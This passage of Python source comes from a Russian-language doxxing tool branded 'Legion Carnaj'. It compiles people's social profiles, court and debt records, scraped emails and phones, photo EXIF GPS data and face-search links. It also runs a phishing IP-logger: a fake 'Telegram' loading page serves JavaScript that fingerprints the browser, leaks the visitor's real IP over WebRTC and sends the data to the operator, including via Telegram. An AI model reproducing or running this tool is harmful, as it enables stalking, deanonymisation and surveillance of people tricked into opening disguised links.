    for base in (f"https://ok.ru/search?st.query={q}", f"https://m.ok.ru/search?st.query={q}"):
        html = fetch(base, timeout=12, mobile=False)
        if not html: continue
        for ln in re.findall(r'href="(/[^"]*?/profile/\d+)"', html)[:20]:
            res["found"].append("https://ok.ru" + ln)
        if res["found"]: break
    if city and res["found"]:
        res["found"] = [u for u in res["found"] if (fetch(u, timeout=8, mobile=False) or "").lower().find(city.lower()) >= 0]
    if res["found"]:
        print(c(f"\n  [i] ОК профили ({len(res['found'])}):", C.GRN))
        for u in res["found"][:20]: print(c(f"      • {u}", C.DIM))
    return res

def fssp_search(fio):
    print(c(f"\n[*] ФССП: {fio}", C.PUR))
    res = {"found": []}
    for d in [f'site:fssp.gov.ru "{fio}"', f'"{fio}" ФССП исполнительное производство']:
        for title, u in ddg(d, limit=6):
            res["found"].append({"title": title, "url": u})
    for it in res["found"][:10]: print(c(f"      • {it['title'][:80]} — {it['url'][:90]}", C.DIM))
    return res

def arbit_search(fio, city=None):
    print(c(f"\n[*] Арбитр: {fio}", C.PUR))
    res = {"found": []}
    dorks = [f'site:kad.arbitr.ru "{fio}"', f'"{fio}" арбитражный суд']
    if city: dorks.append(f'"{fio}" "{city}" арбитраж')
    for d in dorks:
        for title, u in ddg(d, limit=6):
            res["found"].append({"title": title, "url": u})
    for it in res["found"][:10]: print(c(f"      • {it['title'][:80]} — {it['url'][:90]}", C.DIM))
    return res

def _search_with_text(query, city=None, limit=8):
    out = []
    for engine in (ddg, bing, yandex):
        try: links = engine(query, limit=limit)
        except Exception: links = []
        for title, url in links:
            if not url or "duckduckgo.com" in url: continue
            if city and city.lower() not in (title + " " + url).lower(): continue
            html = fetch(url, timeout=10, mobile=False)
            out.append({"title": title[:120], "url": url[:160], "snippet": (_snippet_text(html, url) or title)[:280]})
    seen, dedup = set(), []
    for item in out:
        key = item["url"].split("?")[0]
        if key in seen: continue
        seen.add(key); dedup.append(item)
    return dedup[:25]

def _extract_person_data(texts):
    joined = " ".join(texts)
    return {
        "emails": sorted(set(re.findall(r"[\w\.-]+@[\w\.-]+\.\w+", joined)))[:10],
        "phones": sorted(set(re.findall(r"\+?[78][\s\-\(\)]?\d{3}[\s\-\(\)]?\d{3}[\s\-]?\d{2}[\s\-]?\d{2}", joined)))[:10],
        "social": sorted(set(re.findall(r"https?://(?:vk\.com|ok\.ru|t\.me|instagram\.com|wa\.me|signal\.me)/[^\s\"']+", joined)))[:15],
    }

def fio_search(fio, city=None, year=None):
    fio = " ".join(fio.strip().split())
    print(c(f"\n[*] Поиск по ФИО: {fio}", C.PUR))
    res = {"fio": fio, "city": city, "found": []}
    if len(fio.split()) < 2:
        print(c("  [!] Нужно минимум Фамилия Имя", C.RED)); return res

    vk_items = vk_search_fio(fio, city=city)
    if isinstance(vk_items, list) and vk_items:
        print(c(f"\n  [i] VK API ({len(vk_items)}):", C.GRN))
        for u in vk_items[:15]:
            cty = (u.get("city") or {}).get("title", "—")
            if city and city.lower() not in cty.lower(): continue
            print(c(f"      • {u.get('first_name','')} {u.get('last_name','')} | {cty} | {u.get('bdate','—')} | https://vk.com/id{u.get('id')}", C.DIM))

    base_q = f'"{fio}"'
    if city: base_q += f' "{city}"'
    if year: base_q += f' "{year}"'
    for q in [base_q, f'{base_q} email OR почта', f'{base_q} телефон', f'{base_q} site:vk.com', f'{base_q} site:ok.ru', f'{base_q} site:t.me']:
        res["found"].extend(_search_with_text(q, city=city, limit=5))
    res["found"] = res["found"][:40]
    if res["found"]:
        print(c(f"\n  [i] Страниц: {len(res['found'])}", C.MAG))
        for it in res["found"][:15]:
            print(c(f"\n      • {it['title']}", C.WHT))
            print(c(f"        {it['url']}", C.BLU))
            if it.get("snippet"): print(c(f"        {it['snippet'][:220]}", C.DIM))

    texts = [x.get("snippet", "") + " " + x.get("title", "") for x in res["found"]]
    res["extracted"] = _extract_person_data(texts)
    print(c("\n  [i] Извлечено:", C.MAG))
    for k, v in res["extracted"].items(): print(c(f"      • {k}: {safe_join(v)}", C.DIM))

    res["ok"] = ok_search(fio, city=city)
    res["fssp"] = fssp_search(fio)
    res["arbitr"] = arbit_search(fio, city=city)

    for em in res["extracted"]["emails"][:2]: email_search(em, silent=True)
    for ph in res["extracted"]["phones"][:2]: phone_search(ph, silent=True)
    tg_send(f"FIO {fio}: pages={len(res['found'])} fssp={len(res['fssp']['found'])} arbitr={len(res['arbitr']['found'])}")
    return res

# ============ ФОТО / EXIF ============
def photo_search(image_url):
    enc = urllib.parse.quote(image_url, safe="")
    links = {
        "yandex": f"https://yandex.ru/images/search?rpt=imageview&url={enc}",
        "google": f"https://lens.google.com/uploadbyurl?url={enc}",
        "bing": f"https://www.bing.com/images/searchbyimage/upload?cbir=sbi&imgurl={enc}",
        "lenso": f"https://lenso.ai/en/search/upload?url={enc}",
        "pimeyes": "https://pimeyes.com/en (вставить URL вручную)",
        "facecheck": "https://facecheck.id/ (вставить URL вручную)",
    }
    print(c(f"\n[*] Поиск по фото: {image_url}", C.PUR))
    for name, link in links.items(): print(c(f"      • {name:<12} {link}", C.DIM))
    tg_send("Photo search:\n" + "\n".join(f"{k}: {v}" for k, v in links.items()))
    return links

def exif_extract(path):
    if not shutil.which("exiftool"):
        print(c("  [!] exiftool не установлен: pkg install exiftool", C.RED)); return {}
    out, _ = run(["exiftool", "-json", path], timeout=30)
    try:
        data = json.loads(out)
        if not data: return {}
        exif = data[0]
        keys = ["ImageWidth","ImageHeight","Make","Model","DateTimeOriginal","GPSLatitude","GPSLongitude","GPSPosition","Software","SerialNumber","OwnerName"]
        res = {k: exif.get(k) for k in keys if exif.get(k)}
        print(c(f"\n  [i] EXIF: {path}", C.MAG))
        for k, v in res.items(): print(c(f"      • {k}: {v}", C.DIM))
        tg_send(f"EXIF {path}: {res}")
        return res
    except Exception as e:
        print(c(f"  [!] EXIF: {e}", C.RED)); return {}

# ============ ЛОГГЕР ============
GIF_1X1 = bytes([0x47,0x49,0x46,0x38,0x39,0x61,0x01,0x00,0x01,0x00,0x80,0x00,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0x21,0xf9,0x04,0x01,0x00,0x00,0x00,0x00,0x2c,0x00,0x00,0x00,0x00,0x01,0x00,0x01,0x00,0x00,0x02,0x02,0x44,0x01,0x00,0x3b])

COLLECTOR_JS = r"""
(function(){
  function post(p,o){try{fetch(p,{method:'POST',headers:{'Content-Type':'application/json','X-Auth-Token':'carnaj_secret_2026'},body:JSON.stringify(o),keepalive:true}).catch(()=>{});}catch(e){}}
  var d={};d.url=location.href;d.referrer=document.referrer;d.title=document.title;d.userAgent=navigator.userAgent;d.platform=navigator.platform;d.language=navigator.language;d.cookieEnabled=navigator.cookieEnabled;d.hardwareConcurrency=navigator.hardwareConcurrency;d.deviceMemory=navigator.deviceMemory||null;d.onLine=navigator.onLine;
  d.screen={width:screen.width,height:screen.height,availWidth:screen.availWidth,availHeight:screen.availHeight,colorDepth:screen.colorDepth,pixelDepth:screen.pixelDepth};
  d.window={innerWidth:window.innerWidth,innerHeight:window.innerHeight,devicePixelRatio:window.devicePixelRatio};
  d.timezone=Intl.DateTimeFormat().resolvedOptions().timeZone;d.locale=Intl.DateTimeFormat().resolvedOptions().locale;
  try{var c=document.createElement('canvas');c.width=300;c.height=60;var x=c.getContext('2d');x.textBaseline='top';x.font='16px Arial';x.fillStyle='#f60';x.fillRect(0,0,300,60);x.fillStyle='#069';x.fillText('fingerprint',2,2);d.canvas=c.toDataURL();}catch(e){}
  try{var gl=document.createElement('canvas').getContext('webgl')||document.createElement('canvas').getContext('experimental-webgl');if(gl){var dbg=gl.getExtension('WEBGL_debug_renderer_info');d.webgl={vendor:gl.getParameter(gl.VENDOR),renderer:gl.getParameter(gl.RENDERER),debug:dbg?gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL):null};}}catch(e){}
  try{if(window.RTCPeerConnection){var pc=new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"}]});pc.createDataChannel('');pc.onicecandidate=function(e){if(e.candidate){post('/api/collect',{webrtc_candidate:e.candidate.candidate});}};pc.createOffer().then(function(o){pc.setLocalDescription(o);}).catch(()=>{});setTimeout(function(){try{pc.close();}catch(e){}},2000);}}catch(e){}
  post('/api/collect',d);
})();
"""

def _logger_geoip(ip):
    if ip.startswith(("127.","192.168.","10.","172.")): return {}
    try:
        url = f"http://ip-api.com/json/{urllib.parse.quote(ip)}?fields=status,country,regionName,city,isp,org,as,query,lat,lon,timezone,zip,mobile,proxy,hosting"
        with urllib.request.urlopen(url, timeout=8) as r: d = json.loads(r.read().decode("utf-8","ignore"))
        return d if d.get("status")=="success" else {}
    except Exception: return {}

def _logger_log(data, tag):
    try:
        if os.path.exists(LOG_FILE) and os.path.getsize(LOG_FILE) > 10 * 1024 * 1024:
            bak = LOG_FILE + ".1"
            if os.path.exists(bak): os.remove(bak)
            os.rename(LOG_FILE, bak)
    except Exception: pass
    with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(json.dumps(data, ensure_ascii=False) + "\n")
    payload = data.get("payload") or {}
    if isinstance(payload, dict) and payload.get("webrtc_candidate"):
        raw = payload["webrtc_candidate"]
        try:
            parts = raw.split()
            parsed = {"raw": raw, "ip": None, "port": None, "protocol": None, "type": None}
            if len(parts) >= 5:
                parsed["protocol"] = parts[2]; parsed["ip"] = parts[4]; parsed["port"] = parts[5] if len(parts) > 5 else None
                for i, p in enumerate(parts):
                    if p == "typ" and i + 1 < len(parts): parsed["type"] = parts[i + 1]
            data["webrtc_parsed"] = parsed
        except Exception: pass
    ts = data.get("time", "")[11:19] if data.get("time") else ""
    print(c(f"\n  ╔══ [{tag}] {ts} ══════════════════════════", C.MAG + C.B))
    print(c(f"  ║ IP:   ", C.YEL) + c(data.get("ip","?"), C.WHT))
    geo = data.get("geo", {})
    if geo: print(c(f"  ║ Гео:  ", C.YEL) + c(f"{geo.get('country','?')} / {geo.get('city','?')} / {geo.get('isp','?')}", C.WHT))
    print(c(f"  ║ UA:   ", C.YEL) + c(str(data.get("ua",""))[:100], C.DIM))
    print(c(f"  ╚═══════════════════════════════════════════", C.MAG + C.B))
    try:
        msg = f"[{tag}] {data.get('ip','?')}"
        if geo: msg += f" | {geo.get('country','?')}/{geo.get('city','?')}"
        msg += f" | UA: {str(data.get('ua',''))[:80]}"
        if isinstance(payload, dict):
            if payload.get("screen"):
                s = payload["screen"]; msg += f" | {s.get('width')}x{s.get('height')}"
            if payload.get("timezone"): msg += f" | tz: {payload['timezone']}"
            if payload.get("webrtc_candidate"):
                wp = data.get("webrtc_parsed") or {}
                if wp.get("ip"): msg += f" | rtc: {wp['ip']}:{wp.get('port','?')}"
        tg_send(msg)
    except Exception: pass

class LoggerHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    page_html = ""
    redirect_url = "https://t.me/"
    def log_message(self, fmt, *args): pass
    def _auth_ok(self):
        if self.path.startswith("/api/collect") or self.path.startswith("/log"):
            return self.headers.get("X-Auth-Token", "") == AUTH_TOKEN
        return True
    def _meta(self):
        ip = self.client_address[0]
        for h in ("CF-Connecting-IP","X-Real-IP","X-Forwarded-For"):
            v = self.headers.get(h)
            if v: ip = v.split(",")[0].strip(); break
        ua = self.headers.get("User-Agent","")
        if not ua or len(ua) < 10: ua = "unknown (no UA)"
        return {"time": datetime.now(timezone.utc).isoformat(), "ip": ip, "ua": ua,
                "referer": self.headers.get("Referer",""), "accept_language": self.headers.get("Accept-Language",""),
                "host": self.headers.get("Host",""), "path": self.path, "headers": dict(self.headers), "geo": _logger_geoip(ip)}
    def _send(self, code, body=b"", ctype="text/plain", extra=None):
        self.send_response(code); self.send_header("Content-Type", ctype); self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate"); self.send_header("Access-Control-Allow-Origin", "*"); self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Auth-Token")
        if extra:
            for k, v in extra.items(): self.send_header(k, v)
        self.end_headers()
        if body: self.wfile.write(body)
    def do_OPTIONS(self): self._send(200)
    def do_GET(self):
        p = self.path.split("?")[0]; m = self._meta()
        if p == "/log":
            if not self._auth_ok(): self._send(403, b"forbidden"); return
            try: body = open(LOG_FILE, "rb").read()
            except Exception: body = b""
            self._send(200, body, "application/json"); return
        if p in ("/", "/tg", "/gift", "/profile", "/site") or p.startswith("/t/"):
            m["stage"] = "page_load"; _logger_log(m, "PAGE"); self._send(200, self.page_html.encode("utf-8"), "text/html; charset=utf-8"); return
        if p == "/collector.js": self._send(200, COLLECTOR_JS.encode("utf-8"), "application/javascript"); return
        if p.startswith("/pixel") or p.endswith(".gif"):
            m["stage"] = "pixel"; _logger_log(m, "PIXEL"); self._send(200, GIF_1X1, "image/gif"); return
        m["stage"] = "other_get"; _logger_log(m, "GET"); self._send(302, b"", extra={"Location": self.redirect_url})
    def do_POST(self):
        p = self.path.split("?")[0]; length = int(self.headers.get("Content-Length","0") or 0); body = self.rfile.read(length) if length else b""; m = self._meta()
        if p == "/api/collect" and not self._auth_ok(): self._send(403, b'{"err":"auth"}', "application/json"); return
        try: payload = json.loads(body.decode("utf-8","ignore")) if body else {}
        except Exception: payload = {"raw": body[:2000].decode("utf-8","ignore")}
        m["stage"] = "js_collect" if p == "/api/collect" else "post"; m["payload"] = payload
        _logger_log(m, "JS" if p == "/api/collect" else "POST"); self._send(200, b'{"ok":true}', "application/json")

def _logger_page(redirect_url):
    redirect_js = "" if redirect_url.upper() == "NONE" else f"setTimeout(function(){{location.href='{redirect_url}';}}, 1000);"
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><title>Telegram</title>
<style>body{{background:#0d0a14;color:#cfc4e8;font-family:sans-serif;margin:0;display:flex;align-items:center;justify-content:center;height:100vh;text-align:center}}
.sp{{width:48px;height:48px;border:5px solid #2d1b4e;border-top-color:#a855f7;border-radius:50%;animation:sp 1s linear infinite;margin:0 auto 20px}}
@keyframes sp{{to{{transform:rotate(360deg)}}}}</style></head>
<body><div><div class="sp"></div><div>Проверка соединения…</div></div>
<script src="/collector.js"></script><script>(function(){{var done=false;function go(){{if(done)return;done=true;fetch('/api/ready',{{method:'POST'}}).catch(()=>{{}});{redirect_js}}}setTimeout(go,2500);window.addEventListener('load',function(){{setTimeout(go,1000);}});}})();</script></body></html>"""

def rand_token(n=11): return ''.join(random.choice(string.ascii_letters + string.digits + "_-") for _ in range(n))

def logger_start_async(port, redirect_url):
    LoggerHandler.page_html = _logger_page(redirect_url); LoggerHandler.redirect_url = redirect_url
    srv = HTTPServer(("0.0.0.0", port), LoggerHandler)
    threading.Thread(target=lambda: srv.serve_forever(), daemon=True).start()
    return srv

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except Exception: return "127.0.0.1"

def logger_menu():
    print(c("\n  [6] IP-ЛОГГЕР", C.MAG + C.B))
    print(f"  {c('[1]', C.GRN)} ТГК  {c('/tg/XXXX', C.DIM)}")
    print(f"  {c('[2]', C.PUR)} Подарок  {c('/gift/XXXX', C.DIM)}")
    print(f"  {c('[3]', C.CYN)} Профиль  {c('/profile/XXXX', C.DIM)}")
    print(f"  {c('[4]', C.YEL)} Сайт  {c('/site/XXXX', C.DIM)}")
    print(f"  {c('[5]', C.GRN)} Пиксель  {c('/pixel.gif', C.DIM)}")
    print(f"  {c('[0]', C.RED)} назад")
    ch = input(c("  > ", C.MAG)).strip()
    if ch == "0": return
    port = 8080
    for p in range(8080, 8100):
        try:
            test = socket.socket(); test.bind(("0.0.0.0", p)); test.close(); port = p; break
        except OSError: continue
    redirect = input(c("  Куда редиректить [https://t.me/]: ", C.CYN)).strip() or "https://t.me/"
    srv = logger_start_async(port, redirect)
    token = rand_token()
    base = f"http://{get_local_ip()}:{port}"
    link = {"1": f"{base}/tg/{token}", "2": f"{base}/gift/{token}", "3": f"{base}/profile/{token}",
            "4": f"{base}/site/{token}", "5": f"{base}/pixel.gif"}.get(ch, base)
    print(c(f"\n  Ссылка: {link}", C.GRN))
    print(c(f"  Лог: {LOG_FILE}", C.DIM))
    print(c("  Ctrl+C — стоп.\n", C.YEL))
    tg_send(f"Logger started: {link}")
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print(c("\n  Остановлено.", C.DIM)); srv.shutdown()

# ============ ВХОД ============
def login():
    clear()
    print(c(BANNER, C.MAG))
    print(c("        Legion Carnaj @tguxxp", C.GRN + C.B))
    print(c("═" * 60, C.VIO))
    for _ in range(3):
        try: pw = input(c("  Введите код доступа: ", C.YEL)).strip()
        except (KeyboardInterrupt, EOFError): sys.exit(0)
        if pw == APP_PASSWORD: return True
        print(c("  [!] Неверный код", C.RED))
    print(c("\n  Доступ закрыт.", C.RED))
    return False

def menu():
    while True:
        clear()
        print(c(BANNER, C.MAG))
        print(c("        Legion Carnaj @tguxxp  v3.5", C.GRN + C.B))
        print(c("═" * 60, C.VIO))
        print(f"  {c('[1]', C.GRN)} номер + личность")
        print(f"  {c('[2]', C.PUR)} email")
        print(f"  {c('[3]', C.CYN)} IP")
        print(f"  {c('[4]', C.MAG)} ФИО")
        print(f"  {c('[5]', C.YEL)} ник (700+ сайтов)")
        print(f"  {c('[6]', C.GRN + C.B)} IP-логгер")
        print(f"  {c('[7]', C.CYN)} фото / лицо")
        print(f"  {c('[8]', C.MAG)} EXIF")
        print(f"  {c('[9]', C.PUR)} личность по номеру")
        print(f"  {c('[0]', C.RED)} выход")
        ch = input(c("  > ", C.MAG)).strip()
        if ch == "1":
            v = input(c("  Номер: ", C.CYN)).strip()
            if v: phone_search(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "2":
            v = input(c("  Email: ", C.CYN)).strip()
            if v: email_search(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "3":
            v = input(c("  IP: ", C.CYN)).strip()
            if v: ip_search(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "4":
            fio = input(c("  ФИО: ", C.CYN)).strip()
            if not fio: continue
            city = input(c("  Город: ", C.CYN)).strip() or None
            year = input(c("  Год: ", C.CYN)).strip() or None
            fio_search(fio, city=city, year=year)
            input(c("\n  Enter...", C.DIM))
        elif ch == "5":
            v = input(c("  Ник: ", C.CYN)).strip()
            if v: username_search_fast(v, conc=80)
            input(c("\n  Enter...", C.DIM))
        elif ch == "6":
            logger_menu()
        elif ch == "7":
            v = input(c("  URL изображения: ", C.CYN)).strip()
            if v: photo_search(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "8":
            v = input(c("  Путь к файлу: ", C.CYN)).strip()
            if v: exif_extract(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "9":
            v = input(c("  Номер: ", C.CYN)).strip()
            if v: phone_identity(v)
            input(c("\n  Enter...", C.DIM))
        elif ch == "0":
            break

if __name__ == "__main__":
    if login():
        try: menu()
        except KeyboardInterrupt: print(c("\n  Выход.", C.DIM))